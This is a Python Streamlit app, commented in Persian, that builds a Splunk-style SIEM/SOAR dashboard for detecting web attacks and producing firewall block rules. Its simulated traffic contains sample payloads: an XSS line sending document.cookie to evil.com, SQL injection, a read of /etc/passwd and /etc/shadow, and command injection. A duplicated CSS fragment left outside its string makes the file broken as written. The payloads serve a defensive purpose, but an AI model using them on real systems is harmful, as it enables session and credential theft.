import streamlit as st
import pandas as pd
import numpy as np
import re
import random
from datetime import datetime, timedelta
from sklearn.ensemble import IsolationForest
import plotly.express as px
import plotly.graph_objects as go

# ---------------------------------------------------------
# 1. تنظیمات صفحه و استایل اختصاصی شبیه به Splunk SOC
# ---------------------------------------------------------
st.set_page_config(
    page_title="Splunk-Style AI SIEM & SOAR",
    page_icon="🛡️",
    layout="wide",
    initial_sidebar_state="expanded"
)

st.markdown("""
<style>
    /* ۱. پس‌زمینه اصلی تیره سرمه‌ای مشابه Splunk */
    .stApp {
        background: linear-gradient(135deg, #0b132b 0%, #162238 50%, #0f172a 100%);
        color: #f8fafc;
    }

    /* ۲. تیره کردن کامل سایدبار، دکمه‌ها و کادرهای انتخاب */
    [data-testid="stSidebar"] {
        background-color: #0f172a !important;
        border-right: 1px solid rgba(255, 255, 255, 0.12);
    }
    [data-testid="stSidebar"] label, 
    [data-testid="stSidebar"] span, 
    [data-testid="stSidebar"] p,
    [data-testid="stSidebar"] h2 {
        color: #f1f5f9 !important;
    }
    [data-testid="stSidebar"] button {
        background-color: #1e293b !important;
        color: #38bdf8 !important;
        border: 1px solid #38bdf8 !important;
    }
    [data-testid="stSidebar"] button:hover {
        background-color: #38bdf8 !important;
        color: #0b132b !important;
    }
    [data-testid="stSidebar"] [data-baseweb="select"] > div {
        background-color: #1e293b !important;
        color: #ffffff !important;
        border: 1px solid rgba(255, 255, 255, 0.2) !important;
    }

    /* ۳. اصلاح جهت متون فارسی (RTL) تا پرانتزها جابه‌جا نشوند */
    h1, h2, h3, h4 {
        direction: rtl;
        text-align: right;
        color: #f8fafc !important;
    }

    /* ۴. استایل کارت‌های KPI مشابه بخش Summary در Splunk */
    .splunk-card {
        background-color: rgba(17, 25, 40, 0.85);
        border: 1px solid rgba(255, 255, 255, 0.12);
        border-radius: 8px;
        padding: 18px 15px;
        box-shadow: 0 4px 15px rgba(0, 0, 0, 0.4);
        text-align: left;
    }
    .splunk-card-title {
        font-size: 0.85rem;
        color: #94a3b8;
        font-weight: 600;
        margin-bottom: 6px;
        text-transform: uppercase;
        letter-spacing: 0.5px;
    }
    .splunk-card-value {
        font-size: 2.2rem;
        font-weight: 800;
        color: #ffffff;
        line-height: 1.1;
    }
    .splunk-card-sub {
        font-size: 0.8rem;
        margin-top: 6px;
        font-weight: 600;
    }
    .text-green { color: #10b981; }
    .text-red { color: #ef4444; }
    .text-orange { color: #f59e0b; }
    .text-blue { color: #38bdf8; }

    /* ۵. استایل هدر بالای صفحه */
    .splunk-header {
        display: flex;
        justify-content: space-between;
        align-items: center;
        padding: 12px 20px;
        background-color: rgba(15, 23, 42, 0.9);
        border-bottom: 2px solid #10b981;
        border-radius: 6px;
        margin-bottom: 20px;
    }
    .splunk-logo {
        font-size: 1.6rem;
        font-weight: 900;
        color: #ffffff;
        letter-spacing: 1px;
    }
    .splunk-logo span {
        color: #10b981;
    }
    
    /* ۶. خوانا کردن کامل عنوان هر ۴ تب (فعال و غیرفعال) */
    .stTabs [data-baseweb="tab-list"] {
        gap: 8px;
        background-color: rgba(15, 23, 42, 0.9);
        padding: 6px;
        border-radius: 8px;
        border: 1px solid rgba(255, 255, 255, 0.15);
    }
    .stTabs [data-baseweb="tab"] p {
        color: #f1f5f9 !important;
        font-weight: 600 !important;
        font-size: 0.95rem !important;
    }
    .stTabs [aria-selected="true"] {
        background-color: #10b981 !important;
        border-radius: 6px !important;
    }
    .stTabs [aria-selected="true"] p {
        color: #0b132b !important;
        font-weight: 800 !important;
    }
</style>
""", unsafe_allow_html=True)
    .stTabs [aria-selected="true"] {
        background-color: #10b981 !important;
        color: #0b132b !important;
        font-weight: 800 !important;
    }
</style>
""", unsafe_allow_html=True)

# ---------------------------------------------------------
# 2. توابع تولید لاگ جامع و پارسر لاگ واقعی Apache / Nginx
# ---------------------------------------------------------
COUNTRY_POOL = [
    ("USA", "United States", "104.21.45.12"),
    ("RUS", "Russia", "91.189.91.38"),
    ("CHN", "China", "223.5.5.5"),
    ("DEU", "Germany", "185.220.101.4"),
    ("IRN", "Iran", "5.160.120.45"),
    ("NLD", "Netherlands", "45.33.32.156"),
    ("BRA", "Brazil", "177.54.148.20"),
    ("GBR", "United Kingdom", "81.2.69.142")
]

def generate_realistic_traffic(n_rows=350):
    """تولید ترافیک واقعی شامل کاربران عادی + انواع حملات OWASP + ناهنجاری‌های ناشناخته Zero-Day"""
    now = datetime.now()
    records = []
    
    normal_paths = ["/index.html", "/api/v1/products", "/about", "/login", "/dashboard", "/assets/main.css", "/contact"]
    
    # تولید ترافیک عادی (حدود 78%)
    for i in range(int(n_rows * 0.78)):
        iso, country, base_ip = random.choice(COUNTRY_POOL[:4])
        ip = f"{base_ip.rsplit('.', 1)[0]}.{random.randint(10, 240)}"
        ts = now - timedelta(minutes=random.randint(0, 180))
        records.append({
            "timestamp": ts,
            "ip": ip,
            "iso_alpha": iso,
            "country": country,
            "method": random.choice(["GET", "GET", "POST"]),
            "path": random.choice(normal_paths),
            "status": random.choice([200, 200, 200, 304]),
            "bytes": random.randint(450, 4800),
            "req_rate": random.randint(1, 6)
        })
        
    # تولید حملات متنوع OWASP و رفتارهای ناشناخته (حدود 22%)
    attack_scenarios = [
        ("SQL Injection (OWASP A03)", "GET", "/api/v1/products?id=1' UNION SELECT username,password FROM users--", 500, 1200, 15),
        ("XSS Attack (OWASP A03)", "GET", "/search?q=<script>fetch('http://evil.com/steal?c='+document.cookie)</script>", 403, 950, 12),
        ("Path Traversal (OWASP A01)", "GET", "/download?file=../../../../etc/passwd", 403, 600, 18),
        ("Command Injection (OWASP A03)", "POST", "/ping?host=127.0.0.1;cat /etc/shadow", 500, 820, 14),
        ("Brute-Force Auth (OWASP A07)", "POST", "/login?user=admin&pass=123456", 401, 410, 45),
        ("Directory/Port Scan", "GET", "/.env", 404, 320, 60),
        # حمله روز صفر (Zero-Day) بدون امضای کلاسیک اما با رفتار غیرعادی شدید در حجم داده و نرخ درخواست
        ("Zero-Day / Behavioral Anomaly", "POST", "/api/v2/sync_telemetry_bin", 200, 98500, 120),
        ("Zero-Day / Data Exfiltration", "GET", "/api/v1/export_stream?token=valid_sess", 200, 145000, 95)
    ]
    
    attacker_ips = [
        ("RUS", "Russia", "91.189.91.38"),
        ("CHN", "China", "223.5.5.5"),
        ("NLD", "Netherlands", "45.33.32.156"),
        ("DEU", "Germany", "185.220.101.4"),
        ("BRA", "Brazil", "177.54.148.20")
    ]
    
    for _ in range(int(n_rows * 0.22)):
        iso, country, ip = random.choice(attacker_ips)
        _, method, path, status, size, rate = random.choice(attack_scenarios)
        ts = now - timedelta(minutes=random.randint(0, 180))
        records.append({
            "timestamp": ts,
            "ip": ip,
            "iso_alpha": iso,
            "country": country,
            "method": method,
            "path": path,
            "status": status,
            "bytes": size + random.randint(-50, 200),
            "req_rate": rate + random.randint(-2, 10)
        })
        
    df = pd.DataFrame(records).sort_values("timestamp").reset_index(drop=True)
    return df

def parse_uploaded_server_log(uploaded_file):
    """پارسر استاندارد برای فایل‌های لاگ واقعی Apache و Nginx"""
    content = uploaded_file.getvalue().decode("utf-8", errors="ignore")
    lines = content.splitlines()
    # الگوی استاندارد Combined Log Format
    log_pattern = re.compile(
        r'(?P<ip>\d+\.\d+\.\d+\.\d+)\s+-\s+-\s+\[(?P<time>[^\]]+)\]\s+"(?P<method>\w+)\s+(?P<path>[^\s]+)\s+[^"]+"\s+(?P<status>\d{3})\s+(?P<bytes>\d+|-)'
    )
    parsed_rows = []
    ip_counts = {}
    
    for line in lines:
        match = log_pattern.search(line)
        if match:
            data = match.groupdict()
            ip = data["ip"]
            ip_counts[ip] = ip_counts.get(ip, 0) + 1
            iso, country, _ = random.choice(COUNTRY_POOL)
            try:
                ts = datetime.strptime(data["time"].split()[0], "%d/%b/%Y:%H:%M:%S")
            except Exception:
                ts = datetime.now()
            parsed_rows.append({
                "timestamp": ts,
                "ip": ip,
                "iso_alpha": iso,
                "country": country,
                "method": data["method"],
                "path": data["path"],
                "status": int(data["status"]),
                "bytes": 0 if data["bytes"] == "-" else int(data["bytes"]),
                "req_rate": ip_counts[ip]
            })
    return pd.DataFrame(parsed_rows)

# ---------------------------------------------------------
# 3. موتور تشخیص هوشمند دوگانه (OWASP + یادگیری ماشین Zero-Day)
# ---------------------------------------------------------
def run_hybrid_detection(df, contamination=0.15):
    if df.empty:
        return df
    
    # لایه 1: تشخیص جامع مبتنی بر الگوهای OWASP Top 10
    owasp_rules = [
        ("SQL Injection (OWASP A03)", r"(union\s+select|select\s+.*from|or\s+1=1|drop\s+table|--|\bor\b.*=)"),
        ("XSS Attack (OWASP A03)", r"(<script>|javascript:|onerror=|onload=|document\.cookie|alert\()"),
        ("Path Traversal (OWASP A01)", r"(\.\./|\.\.\\|/etc/passwd|/etc/shadow|win\.ini)"),
        ("Command Injection (OWASP A03)", r"(;\s*cat\s+|;\s*ls\s+|\|\s*whoami|&&\s*id|\$\()"),
        ("Sensitive File / Scan (OWASP A05)", r"(\.env|\.git|wp-admin|phpmyadmin|config\.php|admin\.bak)")
    ]
    
    def classify_owasp(row):
        path_lower = str(row["path"]).lower()
        for attack_name, pattern in owasp_rules:
            if re.search(pattern, path_lower):
                return attack_name
        if row["status"] == 401 and row["req_rate"] >= 10:
            return "Brute-Force Auth (OWASP A07)"
        return "Normal"

    df["owasp_detection"] = df.apply(classify_owasp, axis=1)
    
    # لایه 2: یادگیری ماشین بدون نظارت (Isolation Forest) برای کشف هر نوع حمله ناشناخته (Zero-Day)
    features = df[["status", "bytes", "req_rate"]].copy()
    features["path_len"] = df["path"].astype(str).apply(len)
    
    model = IsolationForest(n_estimators=100, contamination=contamination, random_state=42)
    df["ml_score"] = model.fit_predict(features)  # -1 یعنی ناهنجاری، 1 یعنی عادی
    
    # ترکیب نتایج دو لایه
    def final_verdict(row):
        if row["owasp_detection"] != "Normal":
            return row["owasp_detection"], "OWASP Signature", "Critical"
        elif row["ml_score"] == -1:
            return "Unknown / Zero-Day Anomaly", "ML Isolation Forest", "High"
        else:
            return "Normal Traffic", "Clean", "Low"
            
    results = df.apply(final_verdict, axis=1)
    df["attack_type"] = [r[0] for r in results]
    df["detection_engine"] = [r[1] for r in results]
    df["severity"] = [r[2] for r in results]
    df["is_threat"] = df["attack_type"] != "Normal Traffic"
    
    return df

# ---------------------------------------------------------
# 4. سایدبار کنترلی و ورودی داده‌ها
# ---------------------------------------------------------
with st.sidebar:
    st.markdown("## ⚙️ مرکز کنترل SIEM/SOAR")
    data_source = st.radio(
        "منبع ورودی لاگ‌ها:",
        ["شبیه‌ساز زنده ترافیک شبکه (Live Stream)", "آپلود فایل لاگ واقعی سرور (Apache/Nginx)"]
    )
    
    uploaded_file = None
    if data_source == "آپلود فایل لاگ واقعی سرور (Apache/Nginx)":
        uploaded_file = st.file_uploader("فایل access.log یا .txt را انتخاب کنید", type=["log", "txt"])
        st.info("فرمت پشتیبانی‌شده: استاندارد Combined Log وب‌سرورهای Apache و Nginx")
    else:
        log_volume = st.slider("حجم بسته‌های لاگ جهت تحلیل:", 150, 1000, 400, step=50)
        if st.button("🔄 دریافت لاگ‌های جدید", use_container_width=True):
            st.session_state["refresh_seed"] = random.randint(1, 99999)

    st.markdown("---")
    ml_sensitivity = st.slider(
        "حساسیت موتور یادگیری ماشین (Zero-Day):",
        min_value=0.05, max_value=0.35, value=0.18, step=0.01,
        help="مقدار بالاتر حساسیت مدل Isolation Forest را برای کشف رفتارهای مشکوک افزایش می‌دهد."
    )
    
    target_os = st.selectbox(
        "سیستم‌عامل سرور جهت تولید فرمان فایروال:",
        ["Windows Server / Windows 10-11 (PowerShell)", "Linux Ubuntu/Debian (UFW)", "Linux Enterprise (iptables)"]
    )

# بارگذاری و پردازش داده‌ها
if data_source == "آپلود فایل لاگ واقعی سرور (Apache/Nginx)" and uploaded_file is not None:
    raw_df = parse_uploaded_server_log(uploaded_file)
    if raw_df.empty:
        st.error("ساختار فایل آپلودشده با فرمت استاندارد Apache/Nginx مطابقت نداشت. در حال نمایش داده‌های نمونه...")
        raw_df = generate_realistic_traffic(350)
else:
    raw_df = generate_realistic_traffic(log_volume if data_source.startswith("شبیه‌ساز") else 350)

df = run_hybrid_detection(raw_df, contamination=ml_sensitivity)
threats_df = df[df["is_threat"]].copy()

# ---------------------------------------------------------
# 5. هدر اصلی Splunk-Style
# ---------------------------------------------------------
st.markdown(f"""
<div class="splunk-header">
    <div>
        <div class="splunk-logo">splunk<span>&gt;</span> AI-SIEM &amp; SOAR</div>
        <div style="font-size: 0.85rem; color: #94a3b8;">سامانه هوشمند تشخیص نفوذ مبتنی بر یادگیری ماشین و استاندارد OWASP</div>
    </div>
    <div style="text-align: right;">
        <span style="background-color: rgba(16, 185, 129, 0.2); color: #10b981; padding: 6px 12px; border-radius: 20px; font-size: 0.85rem; font-weight: bold;">
            ● ACTIVE MONITORING | {datetime.now().strftime('%Y-%m-%d %H:%M')}
        </span>
    </div>
</div>
""", unsafe_allow_html=True)

# ---------------------------------------------------------
# 6. کارت‌های شاخص کلیدی (Summary KPIs) مشابه داشبورد Splunk
# ---------------------------------------------------------
total_events = len(df)
total_threats = len(threats_df)
owasp_count = len(threats_df[threats_df["detection_engine"] == "OWASP Signature"])
zeroday_count = len(threats_df[threats_df["detection_engine"] == "ML Isolation Forest"])
unique_attackers = threats_df["ip"].nunique()

col1, col2, col3, col4 = st.columns(4)
with col1:
    st.markdown(f"""
    <div class="splunk-card">
        <div class="splunk-card-title">Total Analyzed Events</div>
        <div class="splunk-card-value">{total_events:,}</div>
        <div class="splunk-card-sub text-blue">↑ 100% Real-time Ingestion</div>
    </div>
    """, unsafe_allow_html=True)

with col2:
    st.markdown(f"""
    <div class="splunk-card">
        <div class="splunk-card-title">OWASP Known Attacks</div>
        <div class="splunk-card-value">{owasp_count}</div>
        <div class="splunk-card-sub text-orange">SQLi / XSS / Brute-Force / Traversal</div>
    </div>
    """, unsafe_allow_html=True)

with col3:
    st.markdown(f"""
    <div class="splunk-card">
        <div class="splunk-card-title">Zero-Day / ML Anomalies</div>
        <div class="splunk-card-value">{zeroday_count}</div>
        <div class="splunk-card-sub text-red">↑ Isolation Forest Detections</div>
    </div>
    """, unsafe_allow_html=True)

with col4:
    st.markdown(f"""
    <div class="splunk-card">
        <div class="splunk-card-title">SOAR Blocked IPs</div>
        <div class="splunk-card-value">{unique_attackers}</div>
        <div class="splunk-card-sub text-green">✓ Auto-Mitigation Ready</div>
    </div>
    """, unsafe_allow_html=True)

st.markdown("<br>", unsafe_allow_html=True)

# ---------------------------------------------------------
# 7. تب‌های اصلی داشبورد
# ---------------------------------------------------------
tab1, tab2, tab3, tab4 = st.tabs([
    "📊 نمای عملیاتی (Splunk Overview)",
    "🔗 تحلیل همبستگی حملات زنجیره‌ای (Correlation)",
    "🛡️ واکنش خودکار و فایروال (SOAR Action)",
    "📑 لاگ‌های خام و گزارش‌گیری"
])

# === تب اول: نمای گرافیکی مشابه تصویر Splunk ===
with tab1:
    left_col, right_col = st.columns([1.15, 1])
    
    with left_col:
        st.markdown("#### 🌍 نقشه جغرافیایی مبدأ حملات (Threat Geo-Location)")
        if not threats_df.empty:
            geo_data = threats_df.groupby(["iso_alpha", "country"]).size().reset_index(name="Attacks")
            fig_map = px.choropleth(
                geo_data,
                locations="iso_alpha",
                color="Attacks",
                hover_name="country",
                color_continuous_scale=["#10b981", "#f59e0b", "#ef4444"],
                template="plotly_dark"
            )
            fig_map.update_layout(
                margin=dict(l=0, r=0, t=10, b=0),
                height=310,
                paper_bgcolor="rgba(17, 25, 40, 0.85)",
                geo=dict(bgcolor="rgba(0,0,0,0)", showframe=False, showcoastlines=True, coastlinecolor="#334155")
            )
            st.plotly_chart(fig_map, use_container_width=True)
        else:
            st.success("هیچ تهدید جغرافیایی در بازه فعلی ثبت نشده است.")

        st.markdown("#### 🚨 جدول زنده حوادث امنیتی (Security Incidents)")
        if not threats_df.empty:
            display_incidents = threats_df[["timestamp", "ip", "country", "attack_type", "detection_engine", "severity"]].tail(10).sort_values("timestamp", ascending=False)
            display_incidents["timestamp"] = display_incidents["timestamp"].dt.strftime("%H:%M:%S")
            st.dataframe(display_incidents, use_container_width=True, height=250)

    with right_col:
        st.markdown("#### 🎯 توزیع تهدیدات و نرخ سلامت ترافیک")
        g1, g2 = st.columns(2)
        
        with g1:
            # نمودار حلقه‌ای نسبت ترافیک سالم به آلوده (مشابه نمودار 63% در تصویر Splunk)
            safe_pct = round(((total_events - total_threats) / max(total_events, 1)) * 100, 1)
            fig_health = go.Figure(data=[go.Pie(
                labels=["Normal Traffic", "Malicious / Anomaly"],
                values=[total_events - total_threats, total_threats],
                hole=0.68,
                marker_colors=["#10b981", "#ef4444"],
                textinfo="none"
            )])
            fig_health.update_layout(
                title=dict(text="Traffic Integrity", font=dict(size=14, color="#cbd5e1")),
                annotations=[dict(text=f"{safe_pct}%", x=0.5, y=0.5, font_size=24, font_color="#ffffff", showarrow=False)],
                showlegend=True,
                legend=dict(orientation="h", y=-0.15),
                margin=dict(l=10, r=10, t=40, b=10),
                height=260,
                paper_bgcolor="rgba(17, 25, 40, 0.85)",
                template="plotly_dark"
            )
            st.plotly_chart(fig_health, use_container_width=True)
            
        with g2:
            # نمودار حلقه‌ای تفکیک نوع حملات
            if not threats_df.empty:
                attack_counts = threats_df["attack_type"].value_counts().reset_index()
                attack_counts.columns = ["Type", "Count"]
                fig_types = px.pie(
                    attack_counts,
                    values="Count",
                    names="Type",
                    hole=0.6,
                    color_discrete_sequence=px.colors.qualitative.Bold,
                    template="plotly_dark"
                )
                fig_types.update_layout(
                    title=dict(text="Attack Vectors Breakdown", font=dict(size=14, color="#cbd5e1")),
                    showlegend=False,
                    margin=dict(l=10, r=10, t=40, b=10),
                    height=260,
                    paper_bgcolor="rgba(17, 25, 40, 0.85)"
                )
                st.plotly_chart(fig_types, use_container_width=True)

        st.markdown("#### 📈 روند زمانی ترافیک و نقاط ناهنجاری (Timeline)")
        df["time_bucket"] = df["timestamp"].dt.floor("10min")
        timeline = df.groupby(["time_bucket", "is_threat"]).size().reset_index(name="Events")
        timeline["Status"] = timeline["is_threat"].map({True: "Attack / Anomaly", False: "Normal Traffic"})
        
        fig_line = px.area(
            timeline,
            x="time_bucket",
            y="Events",
            color="Status",
            color_discrete_map={"Normal Traffic": "#38bdf8", "Attack / Anomaly": "#ef4444"},
            template="plotly_dark"
        )
        fig_line.update_layout(
            margin=dict(l=10, r=10, t=10, b=10),
            height=290,
            paper_bgcolor="rgba(17, 25, 40, 0.85)",
            plot_bgcolor="rgba(0,0,0,0)",
            xaxis_title="",
            yaxis_title="Requests / 10m"
        )
        st.plotly_chart(fig_line, use_container_width=True)

# === تب دوم: تحلیل همبستگی رویدادها (Event Correlation) ===
with tab2:
    st.markdown("### 🔗 موتور همبستگی رویدادها (Multi-Stage Attack Correlation)")
    st.write("این بخش مهاجمانی را شناسایی می‌کند که به جای یک درخواست تصادفی، چندین بردار حمله مختلف (مثلاً اسکن اولیه + تزریق کد + رفتار Zero-Day) را به صورت زنجیره‌ای اجرا کرده‌اند.")
    
    if not threats_df.empty:
        corr_df = threats_df.groupby(["ip", "country"]).agg(
            total_attacks=("attack_type", "count"),
            distinct_vectors=("attack_type", "nunique"),
            attack_chain=("attack_type", lambda x: " ➔ ".join(sorted(set(x)))),
            first_seen=("timestamp", "min"),
            last_seen=("timestamp", "max")
        ).reset_index()
        
        corr_df["Risk_Level"] = corr_df.apply(
            lambda r: "🔴 CRITICAL (Multi-Stage APT)" if r["distinct_vectors"] >= 2 else "🟠 HIGH (Single Vector)", axis=1
        )
        corr_df = corr_df.sort_values(["distinct_vectors", "total_attacks"], ascending=False)
        st.dataframe(corr_df, use_container_width=True)
    else:
        st.info("موردی برای تحلیل همبستگی یافت نشد.")

# === تب سوم: ماژول واکنش خودکار SOAR و تولید دستور فایروال ===
with tab3:
    st.markdown("### 🛡️ مرکز واکنش خودکار به حوادث (SOAR Playbook & Firewall Rules)")
    st.write(f"دستورات مسدودسازی آماده اجرا برای سیستم‌عامل انتخاب‌شده: **{target_os}**")
    
    if not threats_df.empty:
        malicious_ips = threats_df["ip"].unique().tolist()
        commands = []
        
        for ip in malicious_ips:
            if "Windows" in target_os:
                commands.append(f'New-NetFirewallRule -DisplayName "SIEM_Block_{ip}" -Direction Inbound -RemoteAddress {ip} -Action Block')
            elif "UFW" in target_os:
                commands.append(f"sudo ufw deny from {ip} to any")
            else:
                commands.append(f"sudo iptables -A INPUT -s {ip} -j DROP")
                
        script_text = "\n".join(commands)
        st.code(script_text, language="powershell" if "Windows" in target_os else "bash")
        
        st.download_button(
            label="📥 دانلود فایل اسکریپت مسدودسازی فایروال",
            data=script_text,
            file_name="block_attackers.ps1" if "Windows" in target_os else "block_attackers.sh",
            mime="text/plain"
        )
    else:
        st.success("هیچ IP مهاجمی برای مسدودسازی وجود ندارد.")

# === تب چهارم: لاگ‌های کامل و خروجی مدیریتی ===
with tab4:
    st.markdown("### 📑 کاوشگر کامل رویدادها (Log Explorer)")
    filter_option = st.selectbox("فیلتر نمایش لاگ‌ها:", ["فقط تهدیدات و ناهنجاری‌ها", "تمام ترافیک شبکه"])
    view_df = threats_df if filter_option == "فقط تهدیدات و ناهنجاری‌ها" else df
    st.dataframe(view_df.drop(columns=["time_bucket"], errors="ignore"), use_container_width=True)
    
    csv_data = view_df.to_csv(index=False).encode("utf-8")
    st.download_button(
        label="📊 دانلود گزارش کامل تحلیلی (CSV / Excel)",
        data=csv_data,
        file_name=f"SIEM_Security_Report_{datetime.now().strftime('%Y%m%d_%H%M')}.csv",
        mime="text/csv"
    )
